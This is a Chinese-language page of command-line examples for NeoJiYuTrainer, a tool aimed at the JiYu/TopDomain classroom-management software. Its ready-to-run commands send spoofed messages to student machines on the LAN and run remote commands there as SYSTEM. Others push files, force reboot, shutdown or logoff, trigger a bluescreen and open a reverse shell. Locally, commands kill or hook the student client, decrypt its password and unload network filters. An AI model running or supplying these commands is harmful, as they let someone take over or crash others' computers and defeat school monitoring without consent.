# CLI 示例

[返回首页](../../README.md) 丨 [CLI 模式使用说明](Cli.md) 丨 [GUI 模式使用说明](Gui.md)

本文只给可直接改地址运行的示例；参数表、取值与限制见 [CLI 模式使用说明](Cli.md)。以下示例假设终端位于 EXE 所在目录，并把 nightly 文件名简写为 `NeoJiYuTrainer.exe`；正式版提供固定名，nightly 请替换为实际文件名 `NeoJiYuTrainer-v<显示版本>.exe`。示例地址 `10.49.151.29` 为占位地址。

文本消息、远程命令、设备操作与文件传送的 `-ip` 若为末段范围或 `/24`，会先通过 ARP 扫描筛出范围内在线主机，只向在线主机发送或传送；范围内没有在线主机时直接报错。

## 文本消息

```powershell
.\NeoJiYuTrainer.exe remote message -ip 10.49.151.29 -msg "Hello"
```

### 发送多行文本

PowerShell 的 Here-String 可以保留换行、空行与缩进；CLI 不会把字面量 `\n` 转成换行：

```powershell
$message = @'
第一行通知
第二行通知

第四行通知
'@
.\NeoJiYuTrainer.exe remote message -ip 10.49.151.29 -msg $message
```

### 从文件或标准输入读取长文本

```powershell
.\NeoJiYuTrainer.exe remote message -ip 10.49.151.29 --msg-file "notice.txt"
Get-Content -Raw "notice.txt" -Encoding UTF8 | .\NeoJiYuTrainer.exe remote message -ip 10.49.151.29 --msg-file -
```

文件保存为 UTF-8（含 BOM 也可），`--msg-file` 与 `-msg` 不能同时使用。单条报文正文上限约 448 个 UTF-16 单元，超出时自动拆成多条独立报文并逐条发送；接收端不负责合并或确认，改行、空行与部分字符会占用更多容量。

### 指定端口、轮次与间隔

```powershell
.\NeoJiYuTrainer.exe remote message -ip 10.49.151.29 -p 4705 -msg "Test message"
.\NeoJiYuTrainer.exe remote message -ip 10.49.151.29 -msg "Test message" -l 3 -t 10
```

后者发送 3 轮，相邻两轮之间等待 10 秒，最后一轮后不再等待。

## 远程命令

```powershell
.\NeoJiYuTrainer.exe remote command -ip 10.49.151.29 -c "cmd.exe /c ipconfig"
```

命令正文不受报文容量限制，目标以 SYSTEM 身份执行，结果不回传当前终端；目标需允许执行远程命令并能访问发送端 IP 与临时端口。需要看输出请改用 `remote shell`。

### 包含空格的路径

在 PowerShell 中，用外层单引号包裹整条命令，内层双引号包裹带空格的路径：

```powershell
.\NeoJiYuTrainer.exe remote command -ip 10.49.151.29 -c 'cmd.exe /c dir "C:\Program Files"'
```

## 文件传送

```powershell
.\NeoJiYuTrainer.exe remote file -ip 10.49.151.1-10 --file "D:\资料\实验报告.pdf" --file-timeout 180
```

一次传多个文件与文件夹（文件夹递归并保留目录结构）：

```powershell
.\NeoJiYuTrainer.exe remote file -ip 10.49.151.29 --file "D:\资料\实验报告.pdf" "D:\课件" "readme.txt"
```

- 目标通过系统自带 `curl.exe` 下载到当前登录用户桌面，不需开入站端口，需允许远程命令并访问发送端 IP 与临时端口。
- 多目标并发传送（默认最多 64 个目标同时进行），单个目标等待默认 120 秒，某个目标失败会记录原因并继续其余目标；取消或超时后关闭临时服务。
- 输入末段范围或 `/24` 时先通过 ARP 扫描筛出范围内在线主机，只向在线主机传送；范围内没有在线主机时直接报错。
- 自动检测忽略 `198.18.0.0/15` 等虚拟网段，异常时用 `--file-ip 10.49.151.20` 指定发送端 IP。
- 重复路径只保留一次；路径不存在或文件夹为空直接报错。下载先写 `.part` 临时文件，完成或中断后清理。

## 设备操作

```powershell
# 重启 / 关机（固定报文）
.\NeoJiYuTrainer.exe remote device -ip 10.49.151.29 --reboot
.\NeoJiYuTrainer.exe remote device -ip 10.49.151.29 --shutdown

# 注销当前登录用户 / 触发蓝屏（走远程命令通道）
.\NeoJiYuTrainer.exe remote device -ip 10.49.151.29 --logoff
.\NeoJiYuTrainer.exe remote device -ip 10.49.151.29 --bluescreen
```

四个动作互斥。蓝屏只在目标允许执行远程命令时生效，建议选择一台可弃用机器验证，不要在本机或在用设备上试。

## 反弹终端

```powershell
# 本机随机端口监听并下发连接命令
.\NeoJiYuTrainer.exe remote shell -ip 10.49.151.29

# 目标学生端端口不是 4705 时
.\NeoJiYuTrainer.exe remote shell -ip 10.49.151.29 -p 4800

# 目标断开后继续等待重新连接；UDP 丢包时重发连接命令
.\NeoJiYuTrainer.exe remote shell -ip 10.49.151.29 --keep-listening --retry-command 3 --retry-interval 2
```

启动后终端打印监听端口与脚本服务端口，连上后逐条输入命令，`exit` 或 `quit` 结束并断开。一次只能连接一个目标；终端无法取得标准输入时只显示目标输出。

## 局域网扫描

```powershell
# 不写地址：按本机地址默认所在 /24 扫描
.\NeoJiYuTrainer.exe remote scan

# 按指定目标推导 /24，或显式给出起止地址
.\NeoJiYuTrainer.exe remote scan -ip 192.168.1.10
.\NeoJiYuTrainer.exe remote scan --start 192.168.1.1 --end 192.168.1.50
```

结果为每台在线主机的 `[+] IP MAC`，末尾给出总数与在线台数；只扫描同网段能响应 ARP 的主机。

## 启停本机学生端

```powershell
# 只查看进程、端口与路径
.\NeoJiYuTrainer.exe classroom student --list
.\NeoJiYuTrainer.exe classroom student --path
.\NeoJiYuTrainer.exe classroom student --ports

# 按当前状态切换（有可操作学生端就结束，否则启动）
.\NeoJiYuTrainer.exe classroom student

# 只结束指定进程、不等待 2 秒复查
.\NeoJiYuTrainer.exe classroom student --pid 17600 --no-guardian

# 启动时自动查找安装位置，或指定程序路径、记住路径
.\NeoJiYuTrainer.exe classroom student --start
.\NeoJiYuTrainer.exe classroom student --start --exe "C:\Program Files\TopDomain\e-Learning Class Standard\1.00\StudentMain.exe"
.\NeoJiYuTrainer.exe classroom student --set-exe "C:\Program Files\TopDomain\e-Learning Class Standard\1.00\StudentMain.exe"
```

普通权限无法结束受保护学生端时，以管理员身份运行重试。

## 课堂防护与密码

```powershell
# 启动、查看、停止防护
.\NeoJiYuTrainer.exe classroom guard --start
.\NeoJiYuTrainer.exe classroom guard --status
.\NeoJiYuTrainer.exe classroom guard --stop

# 不带动作时直接输出 JSON 状态
.\NeoJiYuTrainer.exe classroom guard

# 调整防护位与策略
.\NeoJiYuTrainer.exe classroom guard --block-terminate on
.\NeoJiYuTrainer.exe classroom guard --allow-control off --band-all on

# 学生端启动时自动加载替换桩（仅 32 位）；关闭并恢复原组件
.\NeoJiYuTrainer.exe classroom guard --startup-hook on
.\NeoJiYuTrainer.exe classroom guard --startup-hook off

# 读取密码；强制按 Knock1 解密
.\NeoJiYuTrainer.exe classroom password
.\NeoJiYuTrainer.exe classroom password --force-knock
```

`--start` 退出后防护继续运行，用 `--stop` 停止；`--startup-hook` 会改动极域安装目录并需要写权限，恢复方式见 [CLI 模式使用说明](Cli.md#classroom-guard课堂防护)。

## 本机 IP 测试

没有第二台设备时把目标指向本机 IPv4 地址，程序照常发送 UDP 报文；本机没有学生端监听对方端口时不会产生实际效果：

```powershell
.\NeoJiYuTrainer.exe remote message -ip 192.168.1.20 -msg "本机测试"
```

需要真实校验报文收发时运行仓库脚本，会自动选择本机地址、在空闲端口接收并验证消息、命令、重启、关机、注销与连续发送：

```powershell
.\.venv\Scripts\python.exe -B .\Scripts\TestLocalIp.py
```

脚本说明见[本机 IP 自测](../Dev/Contributing.md#本机-ip-自测)。

## 设备备注、日志与设置

```powershell
# 设备备注
.\NeoJiYuTrainer.exe names add 讲台机 192.168.1.10
.\NeoJiYuTrainer.exe names resolve 讲台机
.\NeoJiYuTrainer.exe remote message -ip 讲台机 -msg "下课了"
.\NeoJiYuTrainer.exe names list --json

# 日志
.\NeoJiYuTrainer.exe logs tail -n 50 --level ERROR
.\NeoJiYuTrainer.exe logs export --file out.log
.\NeoJiYuTrainer.exe logs delete --level ERROR --grep "超时" --yes
.\NeoJiYuTrainer.exe logs clear --yes

# 设置
.\NeoJiYuTrainer.exe settings show --json
.\NeoJiYuTrainer.exe settings set --kill-mode kernel
.\NeoJiYuTrainer.exe settings set core/classroom/interval 5
.\NeoJiYuTrainer.exe classroom window --interval 5 --allow-top on --json
.\NeoJiYuTrainer.exe classroom window --fake-full
.\NeoJiYuTrainer.exe settings appearance --material acrylic --accent orange --close-behavior tray
.\NeoJiYuTrainer.exe settings hotkey --show-hide "Ctrl+Alt+D" --fake-full "Ctrl+Alt+F"
.\NeoJiYuTrainer.exe settings driver --start
.\NeoJiYuTrainer.exe settings clear-data --yes
```

`settings set KEY VALUE` 只接受已知的 `core` 配置键，先用 `settings show` 确认键名；`clear-data --yes` 不可撤销且会删除 `Data/` 中的设置、备注与日志，已安装的驱动副本保留。

## 调试命令

```powershell
.\NeoJiYuTrainer.exe debug help
.\NeoJiYuTrainer.exe debug help kill
.\NeoJiYuTrainer.exe debug killst
.\NeoJiYuTrainer.exe debug findps StudentMain.exe
.\NeoJiYuTrainer.exe debug ss
.\NeoJiYuTrainer.exe debug jypasswd --force-knock
.\NeoJiYuTrainer.exe debug fuljydrv
.\NeoJiYuTrainer.exe debug unload-netfilter
```

`attack`、`config`、`hide` 需要图形界面；命令清单见 [CLI 模式使用说明](Cli.md#debug调试)。
